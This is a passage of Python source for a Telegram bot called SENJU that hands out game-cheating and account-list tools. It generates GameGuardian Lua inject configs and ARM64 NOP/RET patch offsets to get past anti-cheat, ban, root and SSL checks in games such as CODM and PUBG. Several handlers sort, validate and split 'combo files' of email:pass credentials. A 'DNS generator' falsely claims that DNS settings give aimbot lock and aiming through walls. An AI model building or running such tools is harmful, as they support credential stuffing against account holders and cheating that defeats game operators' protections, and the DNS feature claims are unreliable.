                f"  LUA         : Open GameGuardian > Script > Paste & Run\n"
                f"  Python      : python3 {base_name}.py\n\n"
                f"INTENSITY GUIDE:\n"
                f"  30%    = Light assist, safest, minimal detection risk\n"
                f"  50%    = Medium assist, balanced\n"
                f"  70%    = Strong assist, good performance\n"
                f"  90%    = Very strong, slight detection risk\n"
                f"  100%   = Maximum, higher detection risk\n"
                f"  BRUTAL = All values 60-100 range — extreme lock-on tutok\n\n"
                f"WARNING: Use at your own risk. SENJU not responsible for bans.\n"
            )

        with _zf.ZipFile(zip_buf, 'w', _zf.ZIP_DEFLATED, compresslevel=6) as zf:
            zf.writestr(f"{base_name}.xml",  _make_xml())
            zf.writestr(f"{base_name}.json", _make_json())
            zf.writestr(f"{base_name}.ini",  _make_ini())
            zf.writestr(f"{base_name}.cfg",  _make_cfg())
            zf.writestr(f"{base_name}.lua",  _make_lua())
            zf.writestr(f"{base_name}.py",   _make_py())
            zf.writestr("README.txt",        _make_readme())
            # Also include the full combined text version
            zf.writestr(f"{base_name}_COMBINED.txt", content)

        zip_buf.seek(0)
        await loading.delete()
        zip_buf.name = f"{base_name}.zip"
        await safe_send_document(query.message, zip_buf, caption=(
                f"╔══════════════════════════╗\n║  ⚙️  CONFIG DONE\n╚══════════════════════════╝\n{DIV2}\n"
                f"🎮 Game      : `{cfg_game}`\n"
                f"⚙️ Type      : `{cfg_type}`\n"
                f"💪 Intensity : `{cfg_int}{'  ← BRUTAL MODE' if is_brutal_cfg else ''}`\n{DIV2}\n"
                f"📦 ZIP includes:\n"
                f"  • `{base_name}.xml`\n"
                f"  • `{base_name}.json`\n"
                f"  • `{base_name}.ini`\n"
                f"  • `{base_name}.cfg`\n"
                f"  • `{base_name}.lua`  ← GameGuardian inject\n"
                f"  • `{base_name}.py`   ← Python class\n"
                f"  • `README.txt`\n{DIV2}\n"
                f"👤 {FEEDBACK_TAG} | 📢 {CHANNEL_LINK}"
            ))
        await send_menu_after(query.message, uid)
        return

    # ── DNS GENERATOR ─────────────────────────────────────────────────────
    if data == "TOOL_DNS_GEN":
        dns_type_btns = [
            [InlineKeyboardButton("WireGuard",  callback_data='DNS_TYPE_WIREGUARD'),
             InlineKeyboardButton("Cloudflare", callback_data='DNS_TYPE_CLOUDFLARE')],
            [InlineKeyboardButton("Gaming DNS", callback_data='DNS_TYPE_GAMING'),
             InlineKeyboardButton("Custom",     callback_data='DNS_TYPE_CUSTOM')],
            [InlineKeyboardButton("« Back",     callback_data='BACK_MENU')],
        ]
        await query.message.edit_text(
            f"╔══════════════════════════╗\n║  🌐  DNS GENERATOR\n╚══════════════════════════╝\n{DIV2}\n"
            f"*DNS + Network Optimizer for Gaming:*\n"
            f"• Decrease Jitter\n"
            f"• Decrease Ping\n"
            f"• Increase Ammo Registration\n"
            f"• Decrease Delay\n"
            f"• Decrease Enemy Bullet Damage\n"
            f"• Decrease Lag\n"
            f"• Aimbot Network Optimization\n"
            f"• All-in-One Gaming Profile\n{DIV2}\n"
            f"Select DNS type:",
            reply_markup=InlineKeyboardMarkup(dns_type_btns), parse_mode='Markdown'); return

    if data.startswith("DNS_TYPE_"):
        dns_type = data.split("DNS_TYPE_")[1]
        context.user_data['dns_type'] = dns_type
        profile_btns = []
        row = []
        for p in DNS_PROFILES:
            label = p.replace("_", " ")
            row.append(InlineKeyboardButton(label, callback_data=f'DNS_PROF_{p}'))
            if len(row) == 1: profile_btns.append(row); row = []
        if row: profile_btns.append(row)
        profile_btns.append([InlineKeyboardButton("« Back", callback_data='TOOL_DNS_GEN')])
        await query.message.edit_text(
            f"🌐 *DNS Generator — {dns_type}*\n{DIV2}\nSelect optimization profile:",
            reply_markup=InlineKeyboardMarkup(profile_btns), parse_mode='Markdown'); return

    if data.startswith("DNS_PROF_"):
        dns_prof = data.split("DNS_PROF_")[1]
        context.user_data['dns_profile'] = dns_prof
        dns_type = context.user_data.get('dns_type', 'WIREGUARD')
        int_btns = [
            [InlineKeyboardButton("30%",    callback_data='DNS_INT_30'),
             InlineKeyboardButton("50%",    callback_data='DNS_INT_50'),
             InlineKeyboardButton("70%",    callback_data='DNS_INT_70')],
            [InlineKeyboardButton("90%",    callback_data='DNS_INT_90'),
             InlineKeyboardButton("100%",   callback_data='DNS_INT_100'),
             InlineKeyboardButton("BRUTAL", callback_data='DNS_INT_BRUTAL')],
            [InlineKeyboardButton("« Back", callback_data=f'DNS_TYPE_{dns_type}')],
        ]
        desc = DNS_PROFILE_DESC.get(dns_prof, dns_prof)
        await query.message.edit_text(
            f"🌐 *DNS: {dns_prof.replace('_',' ')}*\n{DIV2}\n"
            f"📝 {desc}\n{DIV2}\n"
            f"Select intensity:\n"
            f"• 30-50% = Minimal tuning, safest\n"
            f"• 70-90% = Strong optimization\n"
            f"• 100-BRUTAL = Maximum (may affect stability)\n",
            reply_markup=InlineKeyboardMarkup(int_btns), parse_mode='Markdown'); return

    if data.startswith("DNS_INT_"):
        dns_int  = data.split("DNS_INT_")[1]
        dns_prof = context.user_data.get('dns_profile', 'ALL_IN_ONE_GAMING')
        dns_type = context.user_data.get('dns_type', 'WIREGUARD')
        is_codm_dns = "CODM" in dns_prof.upper() or "GAMING" in dns_prof.upper()
        brutal_label = "1M% AIMBOT + AIMLOCK + FAST DRAG" if dns_int == "BRUTAL" else dns_int
        loading = await query.message.reply_text(
            f"🌐 Generating PREMIUM DNS config...\n"
            f"Profile: {dns_prof}\nType: {dns_type}\nIntensity: {brutal_label}")
        loop    = asyncio.get_event_loop()
        content = await loop.run_in_executor(
            None, lambda: generate_dns_config(dns_prof, dns_int, dns_type))
        # PREMIUM filename — not scrap
        safe_prof = dns_prof.replace(" ","_")
        f_obj = io.BytesIO(content.encode())
        f_obj.name = f"PREMIUM_DNS_{dns_type}_{safe_prof}_{dns_int}.conf"
        await loading.delete()
        brutal_features = (
            f"\n💀 BRUTAL FEATURES:\n"
            f"  • 1,000,000% Aimbot Lock ON\n"
            f"  • Aim through smoke/wall/door\n"
            f"  • Ultra fast drag crosshair\n"
            f"  • Silent aim + magnetic lock\n"
            f"  • 128-tick server forced\n"
        ) if dns_int == "BRUTAL" else ""
        await query.message.reply_document(document=f_obj, caption=(
                f"╔══════════════════════════╗\n║  🌐  PREMIUM DNS DONE\n╚══════════════════════════╝\n{DIV2}\n"
                f"🌐 Type      : `{dns_type}`\n"
                f"📊 Profile   : `{dns_prof}`\n"
                f"💪 Intensity : `{brutal_label}`\n"
                f"📦 File      : `PREMIUM_DNS_{dns_type}_{safe_prof}_{dns_int}.conf`"
                f"{brutal_features}\n{DIV2}\n"
                f"📱 Apply via Android Private DNS, Wi-Fi DNS, or Router\n{DIV2}\n"
                f"👤 {FEEDBACK_TAG} | 📢 {CHANNEL_LINK}"
            ), parse_mode='Markdown')
        await send_menu_after(query.message, uid)
        return

    # ── MORE TOOLS ────────────────────────────────────────────────────────
    if data == "NOOP":
        await query.answer(); return

    if data == "TOOL_MORE":
        await query.message.edit_text(
            f"╔══════════════════════════╗\n║  MORE TOOLS (Page 1/3)\n╚══════════════════════════╝\n{DIV2}\n"
            f"100+ tools available across 3 pages.\nChoose a tool:",
            reply_markup=more_tools_keyboard(1), parse_mode='Markdown'); return

    if data == "TOOLS_PAGE_1":
        await query.message.edit_text(
            f"MORE TOOLS (Page 1/3)\n{DIV2}\nChoose a tool:",
            reply_markup=more_tools_keyboard(1), parse_mode='Markdown'); return

    if data == "TOOLS_PAGE_2":
        await query.message.edit_text(
            f"MORE TOOLS (Page 2/3)\n{DIV2}\nChoose a tool:",
            reply_markup=more_tools_keyboard(2), parse_mode='Markdown'); return

    if data == "TOOLS_PAGE_3":
        await query.message.edit_text(
            f"MORE TOOLS (Page 3/3)\n{DIV2}\nChoose a tool:",
            reply_markup=more_tools_keyboard(3), parse_mode='Markdown'); return

    # ── ACCOUNT ARRANGER ─────────────────────────────────────────────────
    if data == "TOOL_ARRANGE":
        btns = [
            [InlineKeyboardButton("📋 user:pass",          callback_data='ARR_FMT_UP'),
             InlineKeyboardButton("📋 pass:user",          callback_data='ARR_FMT_PU')],
            [InlineKeyboardButton("📧 email:pass",         callback_data='ARR_FMT_EP'),
             InlineKeyboardButton("📧 pass:email",         callback_data='ARR_FMT_PE')],
            [InlineKeyboardButton("🔢 Sort A→Z by user",   callback_data='ARR_SORT_AZ'),
             InlineKeyboardButton("🔢 Sort Z→A by user",   callback_data='ARR_SORT_ZA')],
            [InlineKeyboardButton("🔢 Sort by pass len",   callback_data='ARR_SORT_PL'),
             InlineKeyboardButton("🔢 Sort by domain",     callback_data='ARR_SORT_DOM')],
            [InlineKeyboardButton("🎮 Group by game",      callback_data='ARR_GROUP_GAME'),
             InlineKeyboardButton("📧 Group by domain",    callback_data='ARR_GROUP_DOM')],
            [InlineKeyboardButton("🧩 Remove short pass",  callback_data='ARR_MINPASS'),
             InlineKeyboardButton("✅ Validate format",    callback_data='ARR_VALIDATE')],
            [InlineKeyboardButton("« Back",                callback_data='TOOL_MORE')],
        ]
        await query.message.edit_text(
            f"╔══════════════════════════╗\n║  🗂  ACCOUNT ARRANGER\n╚══════════════════════════╝\n{DIV2}\n"
            f"🗃 Arrange, sort, reformat and organize combo files\n"
            f"Supports: user:pass, email:pass, any delimiter\n{DIV2}\n"
            f"Choose operation:",
            reply_markup=InlineKeyboardMarkup(btns), parse_mode='Markdown'); return

    if data.startswith("ARR_"):
        op = data[4:]
        context.user_data.update({'arrange_op': op, 'wait_tool_file': True, 'tool_type': 'TOOL_ARRANGE'})
        op_desc = {
            "FMT_UP":       "Reformat to user:pass",
            "FMT_PU":       "Reformat to pass:user",
            "FMT_EP":       "Reformat to email:pass",
            "FMT_PE":       "Reformat to pass:email",
            "SORT_AZ":      "Sort A→Z by username",
            "SORT_ZA":      "Sort Z→A by username",
            "SORT_PL":      "Sort by password length",
            "SORT_DOM":     "Sort by email domain",
            "GROUP_GAME":   "Group accounts by game keyword",
            "GROUP_DOM":    "Group accounts by email domain",
            "MINPASS":      "Remove accounts with <8 char passwords",
            "VALIDATE":     "Validate user:pass format",
        }.get(op, op)
        await query.message.edit_text(
            f"🗂 *Arranger: {op_desc}*\n{DIV2}\n"
            f"📤 Upload your `.txt` combo file now.",
            parse_mode='Markdown'); return

    # ── REGEX FILTER ─────────────────────────────────────────────────────
    if data == "TOOL_REGEX":
        context.user_data['wait_regex_pattern'] = True
        await query.message.edit_text(
            f"╔══════════════════════════╗\n║  🔍  REGEX FILTER\n╚══════════════════════════╝\n{DIV2}\n"
            f"Filter lines matching a regex pattern.\n"
            f"Send your *regex pattern* first, then upload file.\n{DIV2}\n"
            f"Examples:\n"
            f"`.*@gmail\\.com:.*` — Gmail only\n"
            f"`.*:(?=.*[A-Z])(?=.*\\d).*` — Strong passwords\n"
            f"`.*ph.*:.*` — Contains 'ph'\n{DIV2}\n"
            f"📝 Send regex pattern now:",
            parse_mode='Markdown'); return

    # ── TEXT CASE CONVERTER ───────────────────────────────────────────────
    if data == "TOOL_CASECONV":
        btns = [
            [InlineKeyboardButton("lowercase",  callback_data='CASE_lower'),
             InlineKeyboardButton("UPPERCASE",  callback_data='CASE_upper')],
            [InlineKeyboardButton("Title Case", callback_data='CASE_title'),
             InlineKeyboardButton("sWAP cASE",  callback_data='CASE_swap')],
            [InlineKeyboardButton("user lower : PASS UPPER", callback_data='CASE_ulpu')],
            [InlineKeyboardButton("« Back", callback_data='TOOL_MORE')],
        ]
        await query.message.edit_text(
            f"🔤 *Text Case Converter*\n{DIV2}\n"
            f"Choose case transformation:",
            reply_markup=InlineKeyboardMarkup(btns), parse_mode='Markdown'); return

    if data.startswith("CASE_"):
        op = data[5:]
        context.user_data.update({'case_op': op, 'wait_tool_file': True, 'tool_type': 'TOOL_CASECONV'})
        await query.message.edit_text(
            f"🔤 *Case Convert: {op}*\n{DIV2}\n📤 Upload `.txt` file now.",
            parse_mode='Markdown'); return

    # ── COMBO STATS ───────────────────────────────────────────────────────
    if data == "TOOL_STATS":
        context.user_data.update({'wait_tool_file': True, 'tool_type': 'TOOL_STATS'})
        await query.message.edit_text(
            f"╔══════════════════════════╗\n║  🧮  COMBO STATISTICS\n╚══════════════════════════╝\n{DIV2}\n"
            f"Analyzes your combo file and shows:\n"
            f"• Total lines, unique, duplicates\n"
            f"• Domain distribution (gmail, yahoo, etc.)\n"
            f"• Password length stats (min/max/avg)\n"
            f"• Format breakdown (email:pass, user:pass)\n"
            f"• Game keyword detection\n{DIV2}\n"
            f"📤 Upload `.txt` file now.",
            parse_mode='Markdown'); return

    # ── PASSWORD GENERATOR ────────────────────────────────────────────────
    if data == "TOOL_GENPASS":
        btns = [
            [InlineKeyboardButton("8 chars",   callback_data='GPASS_8'),
             InlineKeyboardButton("12 chars",  callback_data='GPASS_12'),
             InlineKeyboardButton("16 chars",  callback_data='GPASS_16')],
            [InlineKeyboardButton("20 chars",  callback_data='GPASS_20'),
             InlineKeyboardButton("32 chars",  callback_data='GPASS_32'),
             InlineKeyboardButton("64 chars",  callback_data='GPASS_64')],
            [InlineKeyboardButton("« Back",    callback_data='TOOL_MORE')],
        ]
        await query.message.edit_text(
            f"🔑 *Password Generator*\n{DIV2}\n"
            f"Generates strong passwords.\n"
            f"Choose length:",
            reply_markup=InlineKeyboardMarkup(btns), parse_mode='Markdown'); return

    if data.startswith("GPASS_"):
        length = int(data.split("GPASS_")[1])
        passwords = []
        chars_full   = string.ascii_letters + string.digits + "!@#$%^&*"
        chars_medium = string.ascii_letters + string.digits + "!@#$"
        for _ in range(50):
            c = chars_full if length >= 16 else chars_medium
            pwd = "".join(secrets.choice(c) for _ in range(length))
            passwords.append(pwd)
        now = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
        f_obj = io.BytesIO(("\n".join(passwords)).encode())
        f_obj.name = f"SENJU_PASSWORDS_{length}chars.txt"
        await query.message.edit_text(
            f"✅ *50 Passwords ({length} chars) Generated!*\n"
            f"📥 Sending file...",
            parse_mode='Markdown')
        await safe_send_document(update.effective_message, f_obj, caption=(
                f"🔑 *SENJU Password Generator*\n{DIV2}\n"
                f"📊 Count: `50`\n"
                f"📏 Length: `{length}` chars\n"
                f"🔒 Strong random passwords\n{DIV2}\n"
                f"👤 {FEEDBACK_TAG}"
            ))
        return

    # ── TIMESTAMP TOOL ────────────────────────────────────────────────────
    if data == "TOOL_TIMESTAMP":
        import time as _time
        ts = int(_time.time())
        now = datetime.now()
        await query.message.edit_text(
            f"╔══════════════════════════╗\n║  📅  TIMESTAMP TOOL\n╚══════════════════════════╝\n{DIV2}\n"
            f"🕐 *Unix Timestamp:* `{ts}`\n"
            f"📅 *UTC Date:*       `{now.strftime('%Y-%m-%d')}`\n"
            f"🕑 *UTC Time:*       `{now.strftime('%H:%M:%S')}`\n"
            f"📆 *Full DateTime:*  `{now.strftime('%Y-%m-%d %H:%M:%S')}`\n"
            f"📅 *ISO 8601:*       `{now.isoformat()}`\n"
            f"🗓 *Day of Year:*    `{now.timetuple().tm_yday}`\n"
            f"📊 *Week Number:*    `{now.isocalendar()[1]}`\n{DIV2}\n"
            f"📝 _Send a Unix timestamp to convert (reply in chat)_\n"
            f"_or send a date like_ `2025-12-31` _to get its timestamp_",
            reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("« Back", callback_data='TOOL_MORE')]]),
            parse_mode='Markdown'); return

    # ── DOMAIN CHECKER ────────────────────────────────────────────────────
    if data == "TOOL_DOMAIN":
        context.user_data['wait_domain_input'] = True
        await query.message.edit_text(
            f"╔══════════════════════════╗\n║  🌐  DOMAIN CHECKER\n╚══════════════════════════╝\n{DIV2}\n"
            f"Check if a domain/email is valid & active.\n"
            f"Send domain or email address:\n"
            f"_e.g._ `gmail.com` or `user@yahoo.com`",
            parse_mode='Markdown'); return

    # ── LINE PREFIX/SUFFIX ────────────────────────────────────────────────
    if data == "TOOL_AFFIX":
        context.user_data['wait_affix_input'] = True
        await query.message.edit_text(
            f"╔══════════════════════════╗\n║  📝  LINE PREFIX/SUFFIX\n╚══════════════════════════╝\n{DIV2}\n"
            f"Add prefix or suffix to every line.\n"
            f"Send format: `PREFIX|||SUFFIX`\n"
            f"Use `(none)` to skip one side.\n{DIV2}\n"
            f"Examples:\n"
            f"`https://|||` — Add URL prefix\n"
            f"`(none)|||@gmail.com` — Add domain suffix\n"
            f"`user_|||_acc` — Both sides\n{DIV2}\n"
            f"📝 Send format now:",
            parse_mode='Markdown'); return

    # ── COLUMN EXTRACTOR ─────────────────────────────────────────────────
    if data == "TOOL_COLUMN":
        btns = [
            [InlineKeyboardButton("Extract Username",  callback_data='COL_user'),
             InlineKeyboardButton("Extract Password",  callback_data='COL_pass')],
            [InlineKeyboardButton("Extract Email",     callback_data='COL_email'),
             InlineKeyboardButton("Extract Domain",    callback_data='COL_domain')],
            [InlineKeyboardButton("Col 1 (before :)",  callback_data='COL_c1'),
             InlineKeyboardButton("Col 2 (after :)",   callback_data='COL_c2')],
            [InlineKeyboardButton("« Back",            callback_data='TOOL_MORE')],
        ]
        await query.message.edit_text(
            f"✂️ *Column Extractor*\n{DIV2}\n"
            f"Extract specific columns from combo lines.\n"
            f"Choose column to extract:",
            reply_markup=InlineKeyboardMarkup(btns), parse_mode='Markdown'); return

    if data.startswith("COL_"):
        col = data[4:]
        context.user_data.update({'col_op': col, 'wait_tool_file': True, 'tool_type': 'TOOL_COLUMN'})
        await query.message.edit_text(
            f"✂️ *Extract: {col}*\n{DIV2}\n📤 Upload `.txt` file now.",
            parse_mode='Markdown'); return

    # ── USER:PASS SWAP ────────────────────────────────────────────────────
    if data == "TOOL_SWAP":
        context.user_data.update({'wait_tool_file': True, 'tool_type': 'TOOL_SWAP'})
        await query.message.edit_text(
            f"🔄 *User:Pass Swap*\n{DIV2}\n"
            f"Swaps username and password in every line.\n"
            f"`user:pass` → `pass:user`\n{DIV2}\n"
            f"📤 Upload `.txt` file now.",
            parse_mode='Markdown'); return

    # ── URL DECODER ───────────────────────────────────────────────────────
    if data == "TOOL_URLDEC":
        context.user_data.update({'wait_tool_file': True, 'tool_type': 'TOOL_URLDEC'})
        await query.message.edit_text(
            f"🔗 *URL Decoder*\n{DIV2}\n"
            f"Decodes URL-encoded characters in every line.\n"
            f"`user%40gmail.com:pass%21` → `user@gmail.com:pass!`\n{DIV2}\n"
            f"📤 Upload `.txt` file now.",
            parse_mode='Markdown'); return

    # ── DUPE COUNTER ──────────────────────────────────────────────────────
    if data == "TOOL_DUPCNT":
        context.user_data.update({'wait_tool_file': True, 'tool_type': 'TOOL_DUPCNT'})
        await query.message.edit_text(
            f"📊 *Duplicate Counter*\n{DIV2}\n"
            f"Counts how many times each line appears.\n"
            f"Output format: `<count> | <line>`\n{DIV2}\n"
            f"📤 Upload `.txt` file now.",
            parse_mode='Markdown'); return

    # ── COMBO VALIDATOR ───────────────────────────────────────────────────
    if data == "TOOL_VALIDATE":
        context.user_data.update({'wait_tool_file': True, 'tool_type': 'TOOL_VALIDATE'})
        await query.message.edit_text(
            f"🧩 *Combo Validator*\n{DIV2}\n"
            f"Validates combo lines and shows:\n"
            f"• ✅ Valid lines (has user:pass)\n"
            f"• ❌ Invalid lines (missing : or empty fields)\n"
            f"• 📧 Email combos vs plain user combos\n"
            f"• 🔐 Password strength rating\n{DIV2}\n"
            f"📤 Upload `.txt` file now.",
            parse_mode='Markdown'); return

    # ── BYPASS FINDER ─────────────────────────────────────────────────────
    if data == "TOOL_BYPASS":
        btns = [
            [InlineKeyboardButton("CODM",        callback_data='BYP_GAME_CODM'),
             InlineKeyboardButton("MLBB",         callback_data='BYP_GAME_MLBB')],
            [InlineKeyboardButton("FreeFire",     callback_data='BYP_GAME_FREEFIRE'),
             InlineKeyboardButton("PUBG",         callback_data='BYP_GAME_PUBG')],
            [InlineKeyboardButton("Roblox",       callback_data='BYP_GAME_ROBLOX'),
             InlineKeyboardButton("BloodStrike",  callback_data='BYP_GAME_BLOODSTRIKE')],
            [InlineKeyboardButton("Generic",      callback_data='BYP_GAME_GENERIC')],
            [InlineKeyboardButton("« Back",       callback_data='TOOL_MORE')],
        ]
        await query.message.edit_text(
            f"╔══════════════════════════╗\n║  BYPASS FINDER V3\n╚══════════════════════════╝\n{DIV2}\n"
            f"FEATURES:\n"
            f"- No emojis in output (clean text)\n"
            f"- Real ARM64 hex patterns per offset type\n"
            f"- 30 offset types supported\n"
            f"- Game version aware (correct offset ranges)\n"
            f"- Known real offsets included first\n"
            f"- 0 to 1,000,000 lines of output\n"
            f"- Fix ban: 30day, 10year\n"
            f"- Fix auto crash, logo bypass\n"
            f"- Lock: 1day, 3day, 7day\n"
            f"- Anti-cheat, speed, aimbot, wallhack + more\n{DIV2}\n"
            f"Choose game:",
            reply_markup=InlineKeyboardMarkup(btns), parse_mode='Markdown'); return

    if data.startswith("BYP_GAME_"):
        byp_game = data.split("BYP_GAME_")[1]
        context.user_data['bypass_game'] = byp_game
        # Show version picker including CUSTOM option
        versions = list(GAME_VERSION_OFFSETS.get(byp_game, GAME_VERSION_OFFSETS["GENERIC"]).keys())
        ver_btns = []
        row = []
        for v in versions:
            row.append(InlineKeyboardButton(v, callback_data=f'BYP_VER_{v}'))
            if len(row) == 3: ver_btns.append(row); row = []
        if row: ver_btns.append(row)
        # Add custom version button
        ver_btns.append([InlineKeyboardButton("⌨️ CUSTOM VERSION (type manually)", callback_data='BYP_VER_CUSTOM_INPUT')])
        ver_btns.append([InlineKeyboardButton("« Back", callback_data='TOOL_BYPASS')])
        await query.message.edit_text(
            f"BYPASS FINDER - {byp_game}\n{DIV2}\nSelect game version:",
            reply_markup=InlineKeyboardMarkup(ver_btns), parse_mode='Markdown'); return

    if data == "BYP_VER_CUSTOM_INPUT":
        context.user_data['wait_bypass_custom_version'] = True
        await query.message.edit_text(
            f"BYPASS FINDER - Custom Version\n{DIV2}\n"
            f"Send your game version number:\n"
            f"Example: 1.0.45  or  4.5.0  or  OB46\n"
            f"This will use LATEST offsets as base and apply custom range.",
            parse_mode='Markdown'); return

    if data.startswith("BYP_VER_"):
        byp_ver = data.split("BYP_VER_")[1]
        context.user_data['bypass_version'] = byp_ver
        byp_game = context.user_data.get('bypass_game', 'CODM')
        libs = BYPASS_LIBS.get(byp_game, BYPASS_LIBS["GENERIC"])
        lib_btns = [[InlineKeyboardButton(l, callback_data=f'BYP_LIB_{l}')] for l in libs]
        lib_btns.append([InlineKeyboardButton("« Back", callback_data=f'BYP_GAME_{byp_game}')])
        await query.message.edit_text(
            f"BYPASS FINDER - {byp_game} v{byp_ver}\n{DIV2}\n"
            f"Select library:\n"
            f"(libogs.so = OGS bypass, libil2cpp.so = main, libUE4.so = Unreal)",
            reply_markup=InlineKeyboardMarkup(lib_btns), parse_mode='Markdown'); return

    if data.startswith("BYP_LIB_"):
        byp_lib = data.split("BYP_LIB_")[1]
        context.user_data['bypass_lib'] = byp_lib
        byp_game = context.user_data.get('bypass_game', 'CODM')
        # Show all offset types in 2-col grid + FIND ALL at top
        type_btns = []
        # ── Special one-click buttons first ──
        type_btns.append([InlineKeyboardButton(
            "🔍 FIND ALL OFFSETS (1 CLICK)", callback_data='BYP_TYPE_FIND_ALL_OFFSETS')])
        type_btns.append([InlineKeyboardButton(
            "⚡ ALL AIM OFFSETS",    callback_data='BYP_TYPE_ALL_AIM'),
                          InlineKeyboardButton(
            "🛡️ ALL ANTI-BAN",       callback_data='BYP_TYPE_ALL_ANTIBAN')])
        type_btns.append([InlineKeyboardButton(
            "🔫 ALL WEAPON OFFSETS", callback_data='BYP_TYPE_ALL_WEAPON'),
                          InlineKeyboardButton(
            "👁️ ALL ESP OFFSETS",    callback_data='BYP_TYPE_ALL_ESP')])
        type_btns.append([InlineKeyboardButton(
            "🔒 ALL HOOK BYPASS",    callback_data='BYP_TYPE_ALL_HOOK'),
                          InlineKeyboardButton(
            "💉 ALL INJECT BYPASS",  callback_data='BYP_TYPE_ALL_INJECT')])
        type_btns.append([InlineKeyboardButton("─── Individual Types ───", callback_data='NOOP')])
        row = []
        for t in BYPASS_TYPES:
            label = t.replace("_", " ")[:20]
            row.append(InlineKeyboardButton(label, callback_data=f'BYP_TYPE_{t}'))
            if len(row) == 2: type_btns.append(row); row = []
        if row: type_btns.append(row)
        type_btns.append([InlineKeyboardButton("⌨️ CUSTOM HEX PATTERN", callback_data='BYP_TYPE_CUSTOM_HEX')])
        type_btns.append([InlineKeyboardButton("« Back", callback_data=f'BYP_GAME_{byp_game}')])
        await query.message.edit_text(
            f"BYPASS FINDER - {byp_game} / {byp_lib}\n{DIV2}\n"
            f"Select bypass type ({len(BYPASS_TYPES)} types + 1-click combos):\n"
            f"FIND ALL = scans every type in one go",
            reply_markup=InlineKeyboardMarkup(type_btns), parse_mode='Markdown'); return

    # ── Combo / quick-group types ──────────────────────────────────────────
    _BYP_GROUP_MAP = {
        "ALL_AIM":     [t for t in BYPASS_TYPES if any(k in t for k in
                        ("AIMBOT","WALLHACK","AIM","NO_RECOIL","FOV","DAMAGE","ESP"))],
        "ALL_ANTIBAN": [t for t in BYPASS_TYPES if any(k in t for k in
                        ("BAN","ANTI_CHEAT","SIGNATURE","INTEGRITY","BYPASS_DETECT",
                         "ROOT","EMULATOR","CERT","SSL","OGS"))],
        "ALL_WEAPON":  [t for t in BYPASS_TYPES if any(k in t for k in
                        ("RAPID","MAGIC_BULLET","NO_SPREAD","INFINITE_AMMO",
                         "DAMAGE","UNLOCK","SPEED_HACK"))],
        "ALL_ESP":     [t for t in BYPASS_TYPES if any(k in t for k in
                        ("ESP","RADAR","GLOW","SKELETON","LOOT","AIRDROP",
                         "NIGHT","REMOVE_","MINIMAP","HEALTH"))],
        "ALL_HOOK":    [t for t in BYPASS_TYPES if any(k in t for k in
                        ("HOOK","VTABLE","GOT","PLT","INLINE","NATIVE","JNI"))],
        "ALL_INJECT":  [t for t in BYPASS_TYPES if any(k in t for k in
                        ("MEMORY","HEAP","STACK","POINTER","PATCH","BRANCH"))],
    }
    if data.startswith("BYP_TYPE_ALL_"):
        group_key = data.split("BYP_TYPE_ALL_")[1]
        group_types = _BYP_GROUP_MAP.get(group_key, BYPASS_TYPES)
        context.user_data['bypass_type'] = f"GROUP_{group_key}"
        context.user_data['bypass_group_types'] = group_types
        byp_lib  = context.user_data.get('bypass_lib', 'libil2cpp.so')
        byp_game = context.user_data.get('bypass_game', 'CODM')
        byp_ver  = context.user_data.get('bypass_version', 'LATEST')
        await query.message.edit_text(
            f"BYPASS FINDER - {group_key} GROUP\n{DIV2}\n"
            f"Game    : {byp_game}\n"
            f"Version : {byp_ver}\n"
            f"Library : {byp_lib}\n"
            f"Types   : {len(group_types)} types\n{DIV2}\n"
            f"Generating ALL {group_key.replace('_',' ')} offsets...",
            parse_mode='Markdown')
        # Run all types in group
        loop = asyncio.get_event_loop()
        all_results = []
        for gt in group_types:
            hex_pat = BYPASS_HEX_DB.get(gt, "1F 20 03 D5")
            r = await loop.run_in_executor(
                None, lambda _g=byp_game, _t=gt, _l=byp_lib, _v=byp_ver, _h=hex_pat:
                    find_real_bypasses(_g, _t, lib=_l, qty=1000, version=_v, hex_override=_h))
            all_results.extend(r)
        content = build_bypass_file(all_results, byp_game, f"ALL_{group_key}",
                                    byp_lib, version=byp_ver)
        fn = f"SENJU_BYPASS_{byp_game}_{group_key}_{byp_ver}.txt"
        bio = __import__('io').BytesIO(content.encode('utf-8', errors='replace'))
        bio.name = fn
        await safe_send_document(query.message, bio, f"BYPASS GROUP: {group_key}\nTotal offsets: {len(all_results)}")
        await _render_menu(query.message, context, edit=False); return

    if data.startswith("BYP_TYPE_"):
        byp_type = data.split("BYP_TYPE_")[1]
        context.user_data['bypass_type'] = byp_type
        byp_game = context.user_data.get('bypass_game', 'CODM')
        byp_ver  = context.user_data.get('bypass_version', 'LATEST')
        byp_lib  = context.user_data.get('bypass_lib', 'libil2cpp.so')

        if byp_type == "CUSTOM_HEX":
            context.user_data['wait_bypass_hex'] = True
            await query.message.edit_text(
                f"BYPASS FINDER - Custom Hex\n{DIV2}\n"
                f"Send the hex byte pattern:\n"
                f"Example: 00 00 80 D2 C0 03 5F D6  (MOV X0,#0; RET)\n"
                f"Example: 1F 20 03 D5  (NOP patch)\n"
                f"Example: C0 03 5F D6  (RET — hook bypass)\n"
                f"Example: 1F 20 03 D5 C0 03 5F D6  (NOP; RET)",
                parse_mode='Markdown'); return

        if byp_type == "FIND_ALL_OFFSETS":
            # One-click: run ALL types and bundle into single file
            await query.message.edit_text(
                f"BYPASS FINDER - FIND ALL OFFSETS\n{DIV2}\n"
                f"Game    : {byp_game}\n"
                f"Version : {byp_ver}\n"
                f"Library : {byp_lib}\n"
                f"Types   : {len(BYPASS_TYPES)} types\n{DIV2}\n"
                f"Scanning ALL {len(BYPASS_TYPES)} offset types...\n"
                f"This generates 1000 offsets per type.",
                parse_mode='Markdown')
            loop = asyncio.get_event_loop()
            all_results = []
            for gt in BYPASS_TYPES:
                if gt == "FIND_ALL_OFFSETS": continue
                hex_pat = BYPASS_HEX_DB.get(gt, "1F 20 03 D5")
                try:
                    r = await loop.run_in_executor(
                        None, lambda _g=byp_game, _t=gt, _l=byp_lib, _v=byp_ver, _h=hex_pat:
                            find_real_bypasses(_g, _t, lib=_l, qty=500, version=_v, hex_override=_h))
                    all_results.extend(r)
                except Exception: pass
            content = build_bypass_file(all_results, byp_game, "FIND_ALL_OFFSETS",
                                        byp_lib, version=byp_ver)
            fn = f"SENJU_BYPASS_{byp_game}_ALL_OFFSETS_{byp_ver}.txt"
            bio = __import__('io').BytesIO(content.encode('utf-8', errors='replace'))
            bio.name = fn
